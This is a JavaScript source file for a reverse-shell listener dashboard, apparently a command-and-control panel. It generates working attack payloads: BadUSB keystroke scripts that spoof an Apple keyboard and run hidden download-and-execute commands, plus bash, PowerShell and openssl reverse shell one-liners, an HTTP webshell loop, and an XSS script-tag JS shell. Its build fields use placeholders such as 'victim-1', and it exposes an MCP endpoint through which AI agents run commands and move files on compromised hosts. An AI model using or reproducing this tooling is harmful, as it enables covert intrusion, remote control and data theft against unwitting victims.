// Short bootstrap URL — the DuckyScript types `curl <this> | sh`, the
// script fetched from here downloads + runs the full binary. Keeps the
// typed payload minimal.
function badUsbShortUrl() {
  const os = app.badUsbOs || "linux";
  const arch = app.badUsbArch || "amd64";
  const tags = app.badUsbTags || "";
  const proto = location.protocol === "https:" ? "https://" : "http://";
  const host = location.host;
  const q = { os, arch };
  if (tags) q.tags = tags;
  if (app.buildToken) q.token = app.buildToken;
  return `${proto}${host}/dl/s?${new URLSearchParams(q)}`;
}

function normalizeHexId(raw) {
  if (!raw) return "";
  const s = raw.trim();
  const m = s.match(/^(0x)?([0-9a-fA-F]{1,4})$/);
  if (!m) return "";
  return "0x" + m[2].toLowerCase();
}

function badUsbScript() {
  const useLoader = app.badUsbLoader;
  const url = useLoader ? badUsbShortUrl() : badUsbDownloadUrl();
  const os = app.badUsbOs || "linux";
  const isMac = os === "darwin" || os === "macos";
  // macOS presents the Keyboard Setup Assistant for unknown HID keyboards.
  // Spoofing an Apple keyboard (VID 0x05ac / PID 0x0281) bypasses that prompt.
  let vid = normalizeHexId(app.badUsbVid);
  let pid = normalizeHexId(app.badUsbPid);
  if (isMac && !vid && !pid) {
    vid = "0x05ac";
    pid = "0x0281";
  }
  const delay = Math.max(0, parseInt(app.badUsbDelay, 10) || 0);
  const device = app.badUsbDevice || "flipper";
  const lines = [];
  if (device === "rubber" && (vid || pid)) {
    const vidPart = vid ? vid.replace(/^0x/i, "").toUpperCase() : "0000";
    const pidPart = pid ? pid.replace(/^0x/i, "").toUpperCase() : "0000";
    lines.push(`ATTACKMODE HID VID_${vidPart} PID_${pidPart}`);
  } else if (device === "flipper" && (vid || pid)) {
    const vidPart = vid ? vid.replace(/^0x/i, "").toLowerCase() : "0000";
    const pidPart = pid ? pid.replace(/^0x/i, "").toLowerCase() : "0000";
    lines.push(`ID ${vidPart}:${pidPart} Apple:Keyboard`);
  }
  if (delay > 0) lines.push("DELAY " + delay);
  if (os === "windows" || os === "win") {
    lines.push("GUI r");
    lines.push("DELAY 500");
    if (useLoader) {
      lines.push("STRING powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -c \"iwr '" + url + "' | iex\"");
    } else {
      lines.push(`STRING $r="${url}"; $o="$env:TEMP\\rsl.exe"; (New-Object Net.WebClient).DownloadFile($r,$o); Start-Process $o`);
    }
    lines.push("ENTER");
  } else if (isMac) {
    lines.push("GUI SPACE");
    lines.push("DELAY 500");
    lines.push("STRING terminal.app");
    lines.push("DELAY 200");
    lines.push("ENTER");
    lines.push("DELAY 800");
    if (useLoader) {
      lines.push("STRING curl -sL '" + url + "' | sh &");
    } else {
      lines.push("STRING curl -sL '" + url + "' -o /tmp/.rsl && chmod +x /tmp/.rsl && /tmp/.rsl &");
    }
    lines.push("ENTER");
    lines.push("DELAY 200");
    lines.push("GUI w");
  } else {
    lines.push("CTRL ALT t");
    lines.push("DELAY 800");
    if (useLoader) {
      lines.push("STRING curl -sL '" + url + "' | sh &");
    } else {
      lines.push("STRING curl -sL '" + url + "' -o /tmp/.rsl && chmod +x /tmp/.rsl && /tmp/.rsl &");
    }
    lines.push("ENTER");
    lines.push("DELAY 200");
    lines.push("CTRL w");
  }
  return lines.join("\n");
}

async function copyBadUsbScript() {
  const script = badUsbScript();
  try {
    await navigator.clipboard.writeText(script);
    app.badUsbCopied = true;
    setTimeout(() => (app.badUsbCopied = false), 1500);
  } catch {
    downloadBadUsbScript();
  }
}

function downloadBadUsbScript() {
  const script = badUsbScript();
  const blob = new Blob([script], { type: "text/plain" });
  const a = document.createElement("a");
  a.href = URL.createObjectURL(blob);
  a.download = "payload.txt";
  document.body.appendChild(a);
  a.click();
  a.remove();
  URL.revokeObjectURL(a.href);
}

// --- Session list stream ---------------------------------------------------
function connectSessionsStream() {
  const ws = new WebSocket(wsUrl("/api/ws/sessions"));

  ws.onmessage = (ev) => {
    let m;
    try {
      m = JSON.parse(ev.data);
    } catch {
      return;
    }
    if (m.type === "snapshot") {
      app.sessions = m.sessions;
      app.hosts = m.hosts || [];
    } else if (m.type === "add") {
      app.sessions = [...app.sessions.filter((s) => s.id !== m.session.id), m.session];
      notifySession(m.session);
    } else if (m.type === "update") {
      app.sessions = app.sessions.map((s) => (s.id === m.session.id ? m.session : s));
    } else if (m.type === "remove") {
      app.sessions = app.sessions.filter((s) => s.id !== m.session.id);
      if (app.currentId === m.session.id) {
        app.currentId = null;
        termCtl.detach();
      }
    } else if (m.type === "host_add") {
      app.hosts = [...app.hosts.filter((h) => h.id !== m.host.id), m.host];
      notifyHost(m.host);
    } else if (m.type === "host_update") {
      app.hosts = app.hosts.map((h) => (h.id === m.host.id ? m.host : h));
    } else if (m.type === "host_remove") {
      app.hosts = app.hosts.filter((h) => h.id !== m.host.id);
    }
    // Auto-select the first live session if nothing is selected.
    if (!app.currentId) {
      const first = liveSessions()[0];
      if (first) selectSession(first.id);
    }
  };

  ws.onclose = () => setTimeout(connectSessionsStream, 1500);
  ws.onerror = () => {
    try {
      ws.close();
    } catch {
      /* ignore */
    }
  };
}

// --- Event log stream ------------------------------------------------------
const LOG_MAX = 500;

function formatTime(ts) {
  const d = new Date(ts);
  return d.toLocaleTimeString(undefined, { hour12: false });
}

function connectLogStream() {
  const since = app.logEntries.length
    ? Math.max(...app.logEntries.map((e) => e.ts))
    : 0;
  const url = wsUrl("/api/ws/log") + (since ? `?since=${since}` : "");
  const ws = new WebSocket(url);
  app.logWs = ws;

  ws.onmessage = (ev) => {
    let entry;
    try {
      entry = JSON.parse(ev.data);
    } catch {
      return;
    }
    app.logEntries = [...app.logEntries, entry].slice(-LOG_MAX);
  };

  ws.onclose = () => {
    app.logWs = null;
    setTimeout(connectLogStream, 1500);
  };
  ws.onerror = () => {
    try {
      ws.close();
    } catch {
      /* ignore */
    }
  };
}

// --- Views -----------------------------------------------------------------
const Brand = () =>
  el(
    "div",
    { class: "brand" },
    el("div", { class: "logo" }, "»_"),
    el(
      "div",
      {},
      el("h1", {}, "REVERSE SHELL"),
      el("div", { class: "sub" }, "listener")
    )
  );

const sessionRow = (s) =>
  el(
    "div",
    {
      class: () =>
        "session " +
        (s.alive ? "" : "dead ") +
        (app.currentId === s.id ? "active" : ""),
      onclick: () => selectSession(s.id),
    },
    el("span", { class: "dot" }),
    el(
      "div",
      { class: "meta" },
      el("div", { class: "remote" }, s.remote),
      el("div", { class: "sub" }, `#${s.id}`)
    ),
    s.kind === "js"
      ? el("span", { class: "badge js" }, "js")
      : el("span", { class: "badge " + s.transport }, s.transport)
  );

const hostRow = (h) =>
  el(
    "div",
    {
      class: "session host",
      onclick: () => openHostDetails(h.id),
    },
    el("span", { class: "dot" }),
    el(
      "div",
      { class: "meta" },
      el("div", { class: "remote" }, h.label || h.hostname || h.remote),
      el(
        "div",
        { class: "sub" },
        `${hostUserAt(h)} · ${h.os}/${h.arch} #${h.id}`
      )
    ),
    el(
      "div",
      { class: "host-quick-actions" },
      h.runtime !== "browser" &&
        el(
          "button",
          {
            class: "btn micro",
            onclick: (e) => {
              e.stopPropagation();
              openHostShell(h.id);
            },
            title: "Open a new PTY shell on this host",
          },
          "+ shell"
        ),
      hostHasFeature(h, FEATURE_JS_SHELL) &&
        el(
          "button",
          {
            class: "btn micro js-btn",
            onclick: (e) => {
              e.stopPropagation();
              openHostJsShell(h.id);
            },
            title: "Open a JavaScript REPL channel on this host",
          },
          "+ js"
        )
    )
  );

const ModalShell = ({ title, onClose, children }) =>
  el(
    "div",
    {
      class: "modal-overlay",
      onclick: (e) => {
        if (e.target.classList.contains("modal-overlay")) onClose();
      },
    },
    el(
      "div",
      { class: "modal" },
      el(
        "div",
        { class: "modal-header" },
        el("div", { class: "modal-title" }, title),
        el(
          "button",
          {
            class: "btn micro",
            onclick: onClose,
            title: "Close",
          },
          "×"
        )
      ),
      el("div", { class: "modal-body" }, ...children)
    )
  );

const BuildModal = () =>
  when(
    () => app.modal === "build",
    () =>
      ModalShell({
        title: () => (app.buildKind === "js" ? "Build JavaScript shell" : "Build Go client"),
        onClose: closeModal,
        children: [
          el(
            "label",
            { class: "field" },
            el("span", {}, "Client type"),
            el(
              "select",
              { onchange: (e) => (app.buildKind = e.target.value) },
              el("option", { value: "go", selected: () => app.buildKind === "go" }, "Go binary (native PTY, files, proxy)"),
              el("option", { value: "js", selected: () => app.buildKind === "js" }, "JavaScript shell (browser & Node 22+)")
            )
          ),
          when(
            () => app.buildKind === "go",
            () => [
              el(
                "label",
                { class: "field" },
                el("span", {}, "Server URL"),
                el("input", {
                  type: "text",
                  placeholder: "ws://1.2.3.4:8080/mux",
                  value: () => app.buildServer,
                  oninput: (e) => (app.buildServer = e.target.value),
                })
              ),
              el(
                "label",
                { class: "field" },
                el("span", {}, "Tags"),
                el("input", {
                  type: "text",
                  placeholder: "victim-1",
                  value: () => app.buildTags,
                  oninput: (e) => (app.buildTags = e.target.value),
                })
              ),
              el(
                "label",
                { class: "field" },
                el("span", {}, "Target"),
                el(
                  "select",
                  { onchange: (e) => (app.buildTarget = e.target.value) },
                  list(
                    () => app.buildTargets,
                    (t) => t,
                    (t) => el("option", { value: t, selected: () => app.buildTarget === t }, t)
                  )
                )
              ),
              el(
                "button",
                { class: "btn", disabled: () => app.building, onclick: downloadClient },
                () => (app.building ? "Building…" : "Download binary")
              ),
            ]
          ),
          when(
            () => app.buildKind === "js",
            () => JsBuilderPanel()
          ),
        ],
      })
  );

const JsBuilderPanel = () => {
  const copyBtn = (key, fn) =>
    el(
      "button",
      {
        class: "btn micro",
        onclick: () =>
          copyText(fn(), () => {
            app.jsCopied = key;
            setTimeout(() => {
              if (app.jsCopied === key) app.jsCopied = "";
            }, 1200);
          }),
      },
      () => (app.jsCopied === key ? "Copied!" : "Copy")
    );
  const snippetBlock = (key, label, fn) =>
    el(
      "div",
      { class: "payload-block" },
      el("div", { class: "list-group-label" }, el("span", {}, label)),
      el("pre", { class: "payload-script" }, fn),
      copyBtn(key, fn)
    );
  return el(
    "div",
    { class: "js-builder" },
    el(
      "label",
      { class: "field" },
      el("span", {}, "Server URL"),
      el("input", {
        type: "text",
        placeholder: defaultMuxUrl(),
        value: () => app.buildServer,
        oninput: (e) => (app.buildServer = e.target.value),
      })
    ),
    el(
      "div",
      { class: "field-row" },
      el(
        "label",
        { class: "field" },
        el("span", {}, "Tags"),
        el("input", {
          type: "text",
          placeholder: "browser-1",
          value: () => app.buildTags,
          oninput: (e) => (app.buildTags = e.target.value),
        })
      ),
      el(
        "label",
        { class: "field" },
        el("span", {}, "Username override (optional)"),
        el("input", {
          type: "text",
          placeholder: "(default)",
          value: () => app.jsUsername,
          oninput: (e) => (app.jsUsername = e.target.value),
        })
      )
    ),
    el(
      "label",
      { class: "field inline" },
      el("input", {
        type: "checkbox",
        checked: () => app.jsReconnect,
        onchange: (e) => (app.jsReconnect = e.target.checked),
      }),
      el("span", {}, "Auto-reconnect on disconnect")
    ),
    el(
      "button",
      { class: "btn", disabled: () => app.building, onclick: downloadJsPayload },
      () => (app.building ? "Building…" : "Download rsl-jsh.js (minified)")
    ),
    snippetBlock("browser", "Browser — <script> tag (HTML / XSS)", () => jsBuilderSnippets().browser),
    snippetBlock("devtools", "Browser — DevTools console", () => jsBuilderSnippets().devtools),
    snippetBlock("node-unix", "Node 22+ — Linux / macOS", () => jsBuilderSnippets().nodeUnix),
    snippetBlock("node-win", "Node 22+ — Windows (cmd / PowerShell)", () => jsBuilderSnippets().nodeWin),
    el(
      "div",
      { class: "js-manual" },
      el("div", { class: "list-group-label" }, el("span", {}, "Usage manual")),
      el(
        "ul",
        {},
        el("li", {}, "No dependencies or native binary required: payload uses built-in WebSocket + JS eval and connects to /mux."),
        el("li", {}, "Browser tabs appear as runtime=browser hosts with a single persistent js channel in the page's global context (document, window, fetch)."),
        el("li", {}, "Browser CSP note: pages sending script-src 'self' without 'unsafe-eval' (including this dashboard) block JS eval(). Test browser shells on pages without a strict CSP, or use the Node payload."),
        el("li", {}, "Node hosts get a persistent VM-backed js REPL (+ js) and regular OS shell channels (+ shell: bash, cmd, powershell, sh)."),
        el("li", {}, "At the js> prompt: top-level await and multi-line blocks work; /reset clears the VM context or pending input; Ctrl+D on an empty line closes the channel."),
        el("li", {}, "BUILD_TOKEN is embedded automatically when set; raw script is available at /dl/jsh?token=...&raw=1."),
        el("li", {}, "AI / MCP: streamable HTTP endpoint at POST /mcp (Bearer API_TOKEN) lets AI agents list hosts, run commands, eval JS, and transfer files. For stdio clients, run: RSL_URL=" + location.origin + " RSL_TOKEN=YOUR_API_TOKEN npm run mcp")
      )
    ),
    snippetBlock("mcp", "MCP — Claude Code (streamable HTTP)", () =>
      `claude mcp add --transport http reverse-shell-listener ${location.origin}/mcp --header "Authorization: Bearer ${app.apiToken || "YOUR_API_TOKEN"}"`
    )
  );
};

const MCP_TOOLS = [
  ["list_hosts / list_sessions", "List connected mux hosts, channels, and active sessions."],
  ["open_shell / run_command", "Open a PTY or JS channel and run one-off commands or shell scripts."],
  ["js_eval", "Evaluate JavaScript in a persistent browser page or Node VM context."],
  ["read_output / write_stdin / resize_session / upgrade_pty / close_session", "Interact with interactive shells (vim, top, ssh, python, etc.)."],
  ["fs_list / fs_stat / download_file / upload_file", "Browse remote directories and transfer files up to 64 MB."],
  ["get_payload_snippets", "Generate ready-to-run reverse shell one-liners and implant scripts."],
];

const McpModal = () => {
  const baseUrl = () => location.origin;
  const token = () => app.apiToken || "YOUR_API_TOKEN";
  const httpUrl = () => `${baseUrl()}/mcp`;
  const copyBtn = (key, fn) =>
    el(
      "button",
      {
        class: "btn micro",
        onclick: () =>
          copyText(fn(), () => {
            app.mcpCopied = key;
            setTimeout(() => {
              if (app.mcpCopied === key) app.mcpCopied = "";
            }, 1200);
          }),
      },
      () => (app.mcpCopied === key ? "Copied!" : "Copy")
    );
  const block = (key, label, fn) =>
    el(
      "div",
      { class: "payload-block" },
      el("div", { class: "list-group-label" }, el("span", {}, label)),
      el("pre", { class: "payload-script" }, fn),
      copyBtn(key, fn)
    );
  return when(
    () => app.modal === "mcp",
    () =>
      ModalShell({
        title: "Connect MCP server",
        onClose: closeModal,
        children: [
          when(
            () => !app.apiToken,
            () =>
              el(
                "div",
                { class: "file-manager-error" },
                "API_TOKEN is not set on the server. Set API_TOKEN in the environment and restart to enable /mcp."
              )
          ),
          el(
            "p",
            { class: "sub" },
            "Streamable HTTP MCP endpoint (stateless POST /mcp, authenticated with API_TOKEN). Exposes 15 tools for hosts, shells, JS eval, file transfer, and payload generation."
          ),
          block("claude", "Claude Code — HTTP transport", () =>
            `claude mcp add --transport http reverse-shell-listener ${httpUrl()} --header "Authorization: Bearer ${token()}"`
          ),
          block("json", "Cursor / VS Code / Windsurf — mcp.json", () =>
            JSON.stringify(
              {
                mcpServers: {
                  "reverse-shell-listener": {
                    type: "http",
                    url: httpUrl(),
                    headers: { Authorization: `Bearer ${token()}` },
                  },
                },
              },
              null,
              2
            )
          ),
          block("codex", "Codex CLI — ~/.codex/config.toml", () =>
            `[mcp_servers.reverse-shell-listener]\nurl = "${httpUrl()}"\nhttp_headers = { Authorization = "Bearer ${token()}" }`
          ),
          block("stdio-cmd", "Local stdio bridge — command", () =>
            `RSL_URL=${baseUrl()} RSL_TOKEN=${token()} npm run mcp`
          ),
          block("stdio-json", "Claude Desktop / stdio-only clients — claude_desktop_config.json", () =>
            JSON.stringify(
              {
                mcpServers: {
                  "reverse-shell-listener": {
                    command: "npm",
                    args: ["run", "mcp"],
                    cwd: "/path/to/reverse-shell-listener",
                    env: {
                      RSL_URL: baseUrl(),
                      RSL_TOKEN: token(),
                    },
                  },
                },
              },
              null,
              2
            )
          ),
          el(
            "div",
            { class: "js-manual" },
            el("div", { class: "list-group-label" }, el("span", {}, "Available tools")),
            el(
              "ul",
              {},
              ...MCP_TOOLS.map(([name, desc]) =>
                el("li", {}, el("code", {}, name), " — ", desc)
              )
            )
          ),
        ],
      })
  );
};

const BadUsbModal = () =>
  when(
    () => app.modal === "badusb",
    () =>
      ModalShell({
        title: "BadUSB / DuckyScript",
        onClose: closeModal,
        children: [
          el(
            "label",
            { class: "field" },
            el("span", {}, "OS"),
            el(
              "select",
              {
                onchange: (e) => (app.badUsbOs = e.target.value),
              },
              el("option", { value: "linux", selected: () => app.badUsbOs === "linux" }, "linux"),
              el("option", { value: "windows", selected: () => app.badUsbOs === "windows" }, "windows"),
              el("option", { value: "darwin", selected: () => app.badUsbOs === "darwin" }, "darwin")
            )
          ),
          el(
            "label",
            { class: "field" },
            el("span", {}, "Device"),
            el(
              "select",
              {
                onchange: (e) => (app.badUsbDevice = e.target.value),
              },
              el("option", { value: "flipper", selected: () => app.badUsbDevice === "flipper" }, "Flipper Zero / BadUSB"),
              el("option", { value: "rubber", selected: () => app.badUsbDevice === "rubber" }, "USB Rubber Ducky / Bash Bunny")
            )
          ),
          el(
            "label",
            { class: "field" },
            el("span", {}, "Arch"),
            el(
              "select",
              {
                onchange: (e) => (app.badUsbArch = e.target.value),
              },
              ["amd64", "arm64", "arm-7", "386", "mipsle-softfloat"].map((a) =>
                el("option", { value: a, selected: () => app.badUsbArch === a }, a)
              )
            )
          ),
          el(
            "label",
            { class: "field" },
            el("span", {}, "Tags"),
            el("input", {
              type: "text",
              placeholder: "victim-1",
              value: () => app.badUsbTags,
              oninput: (e) => (app.badUsbTags = e.target.value),
            })
          ),
          el(
            "label",
            { class: "field" },
            el("span", {}, "USB VID (optional, e.g. 0x1234)"),
            el("input", {
              type: "text",
              placeholder: "0x1234",
              value: () => app.badUsbVid,
              oninput: (e) => (app.badUsbVid = e.target.value),
            })
          ),
          el(
            "label",
            { class: "field" },
            el("span", {}, "USB PID (optional, e.g. 0x5678)"),
            el("input", {
              type: "text",
              placeholder: "0x5678",
              value: () => app.badUsbPid,
              oninput: (e) => (app.badUsbPid = e.target.value),
            })
          ),
          el(
            "label",
            { class: "field" },
            el("span", {}, "Initial delay (ms)"),
            el("input", {
              type: "number",
              min: 0,
              step: 100,
              value: () => app.badUsbDelay,
              oninput: (e) => (app.badUsbDelay = e.target.value),
            })
          ),
          el(
            "label",
            { class: "field checkbox" },
            el("input", {
              type: "checkbox",
              checked: () => app.badUsbLoader,
              onchange: (e) => (app.badUsbLoader = e.target.checked),
            }),
            el("span", {}, "Use bootstrap loader (shorter payload, downloads binary at runtime)")
          ),
          el(
            "div",
            { class: "ducky-preview" },
            el("div", { class: "list-group-label" }, el("span", {}, "Script")),
            el("pre", { class: "ducky-script" }, () => badUsbScript())
          ),
          el(
            "div",
            { class: "modal-actions" },
            el(
              "button",
              { class: "btn", onclick: copyBadUsbScript },
              () => (app.badUsbCopied ? "Copied!" : "Copy")
            ),
            el(
              "button",
              { class: "btn", onclick: downloadBadUsbScript },
              "Download .txt"
            )
          ),
        ],
      })
  );

const PayloadsModal = () =>
  when(
    () => app.payloadsOpen,
    () => {
      const host = location.host;
      const hostname = location.hostname;
      const httpProto = location.protocol === "https:" ? "https" : "http";
      const wsProto = location.protocol === "https:" ? "wss" : "ws";
      const token = app.buildToken || "YOUR_BUILD_TOKEN";
      const makeTcpPayload = () => {
        if (app.payloadOs === "windows") {
          return `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('${hostname}',1337); $stream = $client.GetStream(); [byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){ $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i); $sendback = (iex $data 2>&1 | Out-String); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush() }"`;
        }
        return `bash -i >& /dev/tcp/${hostname}/1337 0>&1`;
      };
      const makeTlsPayload = () => {
        if (app.payloadOs === "windows") {
          return `# TLS on Windows requires OpenSSL or a .NET client; use the mux client instead`;
        }
        return `mkfifo /tmp/f; /bin/sh -i </tmp/f 2>&1 | openssl s_client -quiet -connect ${hostname}:1338 >/tmp/f`;
      };
      const makeWebPayload = () => {
        const H = `${httpProto}://${host}`;
        if (app.payloadOs === "windows") {
          return `$H = '${H}'; $T = '${token}'\n$ID = (Invoke-WebRequest -Uri "$H/webshell/register?token=$T" -UseBasicParsing).Content\nwhile ($true) {\n  $C = (Invoke-WebRequest -Uri "$H/webshell/$ID/poll" -Headers @{'X-RSL-Token'=$T} -UseBasicParsing).Content\n  if ($C) { $O = Invoke-Expression $C 2>&1 | Out-String }\n  Invoke-WebRequest -Uri "$H/webshell/$ID/output" -Method POST -Headers @{'X-RSL-Token'=$T} -Body $O -UseBasicParsing | Out-Null\n  Start-Sleep -Seconds 1\n}`;
        }
        return `H=${httpProto}://${host}; T=${token}\nID=$(curl -s "$H/webshell/register?token=$T")\nwhile :; do\n  C=$(curl -s -H "X-RSL-Token: $T" "$H/webshell/$ID/poll")\n  [ -n "$C" ] && O=$(printf '%s' "$C" | sh 2>&1)\n  curl -s -H "X-RSL-Token: $T" --data-binary "$O" "$H/webshell/$ID/output"\ndone`;
      };
      const makeMuxPayload = () => {
        if (app.payloadOs === "windows") {
          return `$env:RSL_SERVER = '${wsProto}://${host}/mux'; $env:RSL_BUILD_TOKEN = '${token}'; .\\rsl-client.exe`;
        }
        return `RSL_SERVER=${wsProto}://${host}/mux RSL_BUILD_TOKEN=${token} ./rsl-client`;
      };
      const makeMuxDownloadPayload = () => {
        if (app.payloadOs === "windows") {
          return `Invoke-WebRequest -Uri '${httpProto}://${host}/dl?token=${token}&os=${app.payloadOs}&arch=${app.payloadArch}' -OutFile "$env:TEMP\\rsl.exe"\nStart-Process "$env:TEMP\\rsl.exe" -WindowStyle Hidden`;
        }
        return `curl -sL '${httpProto}://${host}/dl?token=${token}&os=${app.payloadOs}&arch=${app.payloadArch}' -o /tmp/rsl\nchmod +x /tmp/rsl\n/tmp/rsl &`;
      };
      const makeJsBrowserPayload = () =>
        `<script src="${httpProto}://${host}/dl/jsh?token=${token}"></script>\n\n// Or paste in DevTools console:\nfetch('${httpProto}://${host}/dl/jsh?token=${token}').then(r => r.text()).then(eval)`;
      const makeJsNodePayload = () => {
        if (app.payloadOs === "windows") {
          return `node -e "fetch('${httpProto}://${host}/dl/jsh?token=${token}').then(r => r.text()).then(eval)"`;
        }
        return `curl -sL '${httpProto}://${host}/dl/jsh?token=${token}' | node`;
      };
      const copy = (fn) =>
        navigator.clipboard.writeText(typeof fn === "function" ? fn() : fn).catch(() => {});
      const block = (title, fn) =>
        el(
          "div",
          { class: "payload-block" },
          el("div", { class: "list-group-label" }, el("span", {}, typeof title === "function" ? title() : title)),
          el("pre", { class: "payload-script" }, fn),
          el(
            "button",
            { class: "btn micro", onclick: () => copy(fn) },
            "Copy"
          )
        );
      const allPayloads = () =>
        `# Raw TCP\n${makeTcpPayload()}\n\n` +
        `# TLS\n${makeTlsPayload()}\n\n` +
        `# HTTP webshell\n${makeWebPayload()}\n\n` +
        `# Mux / Go client\n${makeMuxPayload()}\n\n` +
        `# Mux / download & run (${app.payloadOs}/${app.payloadArch})\n${makeMuxDownloadPayload()}\n\n` +
        `# JS shell — browser\n${makeJsBrowserPayload()}\n\n` +
        `# JS shell — Node 22+\n${makeJsNodePayload()}`;
      const copyAll = async () => {
        try {
          await navigator.clipboard.writeText(allPayloads());
          app.payloadsCopiedAll = true;
          setTimeout(() => (app.payloadsCopiedAll = false), 1500);
        } catch {
          /* ignore */
        }
      };
      return ModalShell({
        title: "Payloads",
        onClose: closePayloads,
        children: [
          el(
            "div",
            { class: "payload-options" },
            el(
              "label",
              { class: "field inline" },
              el("span", {}, "OS"),
              el(
                "select",
                { onchange: (e) => (app.payloadOs = e.target.value) },
                [
                  ["linux", "linux"],
                  ["windows", "windows"],
                  ["darwin", "macOS"],
                ].map(([value, label]) =>
                  el("option", { value, selected: () => app.payloadOs === value }, label)
                )
              )
            ),
            el(
              "label",
              { class: "field inline" },
              el("span", {}, "Arch"),
              el(
                "select",
                { onchange: (e) => (app.payloadArch = e.target.value) },
                ["amd64", "arm64", "arm-7", "386", "mipsle-softfloat"].map((a) =>
                  el("option", { value: a, selected: () => app.payloadArch === a }, a)
                )
              )
            ),
            el(
              "button",
              { class: "btn", onclick: copyAll },
              () => (app.payloadsCopiedAll ? "Copied all!" : "Copy all")
            )
          ),
          block("Raw TCP", makeTcpPayload),
          block("TLS", makeTlsPayload),
          block("HTTP webshell", makeWebPayload),
          block("Mux / Go client", makeMuxPayload),
          block(() => `Mux / download & run (${app.payloadOs}/${app.payloadArch})`, makeMuxDownloadPayload),
          block("JS shell / Browser (console or <script>)", makeJsBrowserPayload),
          block("JS shell / Node 22+", makeJsNodePayload),
        ],
      });
    }
  );

const HostDetails = () =>
  when(
    () => app.hostDetailsId !== null,
    () => {
      const h = currentHost();
      if (!h) {
        app.hostDetailsId = null;
        return el("div");
      }
      const channelSessions = (h.channelList || []).map((c) => {
        const s = app.sessions.find((s) => s.id === c.sessionId);
        return { ...c, session: s };
      });
      return el(
        "div",
        {
          class: "host-details-overlay",
          onclick: (e) => {
            if (e.target.classList.contains("host-details-overlay")) closeHostDetails();
          },
        },
        el(
          "div",
          { class: "host-details" },
          el(
            "div",
            { class: "host-details-header" },
            el(
              "div",
              { class: "host-details-title" },
              el("div", { class: "remote" }, h.label || h.hostname || h.remote),
              el(
                "div",
                { class: "sub" },
                `${hostUserAt(h)} · ${h.os}/${h.arch} · ${h.id}`
              )
            ),
            el(
              "button",
              {
                class: "btn micro",
                onclick: closeHostDetails,
                title: "Close",
              },
              "×"
            )
          ),
          el(
            "div",
            { class: "host-details-meta" },
            kv("Remote", h.remote),
            kv("Runtime", h.runtime || "go"),
            kv("Tags", h.tags || "—"),
            kv("Status", h.alive ? "alive" : "dead"),
            kv("Channels", `${h.channels || 0}`),
            kv("Created", new Date(h.createdAt).toLocaleString())
          ),
          el(
            "div",
            { class: "list-group-label" },
            el("span", {}, "Channels"),
            el("span", {}, () => `${channelSessions.length}`)
          ),
          when(
            () => channelSessions.length === 0,
            () => el("div", { class: "empty" }, "No open channels")
          ),
          ...channelSessions.map((c) =>
            el(
              "div",
              {
                class: "channel-row " + (c.alive ? "" : "dead"),
                onclick: () => {
                  if (c.alive && c.sessionId) {
                    selectSession(c.sessionId);
                    closeHostDetails();
                  }
                },
              },
              el("span", { class: "dot" }),
              el(
                "div",
                { class: "meta" },
                el("div", { class: "remote" }, `ch#${c.channelId} → ${c.sessionId}`),
                el(
                  "div",
                  { class: "sub" },
                  `${c.kind === "js" ? "JavaScript REPL · " : ""}${c.alive ? "alive" : "exited"}`
                )
              ),
              el(
                "span",
                { class: "badge " + (c.alive ? (c.kind === "js" ? "js" : "mux") : "dead") },
                c.alive ? (c.kind === "js" ? "js" : "mux") : "dead"
              )
            )
          ),
          when(
            () => hostHasFeature(h, FEATURE_FILE_MANAGER),
            () => FileManagerPanel(h)
          ),
          when(
            () => hostHasFeature(h, FEATURE_FILE_TRANSFER),
            () => FileTransferPanel(h)
          ),
          el(
            "div",
            { class: "host-details-actions" },
            h.runtime !== "browser" &&
              el(
                "button",
                {
                  class: "btn",
                  disabled: () => !h.alive,
                  onclick: () => {
                    openHostShell(h.id);
                    closeHostDetails();
                  },
                },
                "+ new shell"
              ),
            when(
              () => hostHasFeature(h, FEATURE_JS_SHELL),
              () =>
                el(
                  "button",
                  {
                    class: "btn js-btn",
                    disabled: () => !h.alive,
                    onclick: () => {
                      openHostJsShell(h.id);
                      closeHostDetails();
                    },
                  },
                  "+ JS shell"
                )
            ),
            el(
              "button",
              {
                class: "btn danger",
                disabled: () => !h.alive,
                onclick: () => selfDestructHost(h.id),
              },
              "Self-destruct"
            )
          ),
          when(
            () => app.proxyEnabled && hostHasFeature(h, FEATURE_PROXY),
            () => ProxyPanel(h)
          )
        )
      );
    }
  );

const ProxyPanel = (h) => {
  const url = app.proxyUrl;
  const token = app.proxyToken;
  const auth = `${h.id}:${token}`;
  const curlExample = `curl -x ${url} -U ${auth} https://example.com`;
  return el(
    "div",
    { class: "proxy-panel" },
    el("div", { class: "list-group-label" }, el("span", {}, "HTTP proxy")),
    el(
      "div",
      { class: "proxy-row" },
      el("span", { class: "proxy-label" }, "URL"),
      el("code", { class: "proxy-value" }, url),
      el(
        "button",
        { class: "btn micro", onclick: () => copyText(url) },
        "Copy"
      )
    ),
    el(
      "div",
      { class: "proxy-row" },
      el("span", { class: "proxy-label" }, "Basic auth"),
      el("code", { class: "proxy-value" }, auth),
      el(
        "button",
        { class: "btn micro", onclick: () => copyText(auth) },
        "Copy"
      )
    ),
    el(
      "div",
      { class: "proxy-example" },
      el("div", { class: "proxy-label" }, "Example"),
      el("code", {}, curlExample),
      el(
        "button",
        { class: "btn micro", onclick: () => copyText(curlExample) },
        "Copy"
      )
    )
  );
};

const FileTransferPanel = (h) => {
  const hostTransfers = app.fileTransfers[h.id] || {};
  const transfers = Object.values(hostTransfers);
  const uploadPath = () => app.hostUploadPath[h.id] || "";
  const downloadPath = () => app.hostDownloadPath[h.id] || "";
  const setUploadPath = (v) => {
    app.hostUploadPath = { ...app.hostUploadPath, [h.id]: v };
  };
  const setDownloadPath = (v) => {
    app.hostDownloadPath = { ...app.hostDownloadPath, [h.id]: v };
  };
  return el(
    "div",
    { class: "file-transfer" },
    el("div", { class: "list-group-label" }, el("span", {}, "Files")),
    when(
      () => !h.alive,
      () => el("div", { class: "empty" }, "Host is offline")
    ),
    when(
      () => h.alive,
      () =>
        el(
          "div",
          { class: "file-actions" },
          el(
            "label",
            { class: "field" },
            el("span", {}, "Upload to host"),
            el("input", {
              type: "text",
              placeholder: "/tmp/file.bin",
              value: uploadPath,
              oninput: (e) => setUploadPath(e.target.value),
            })
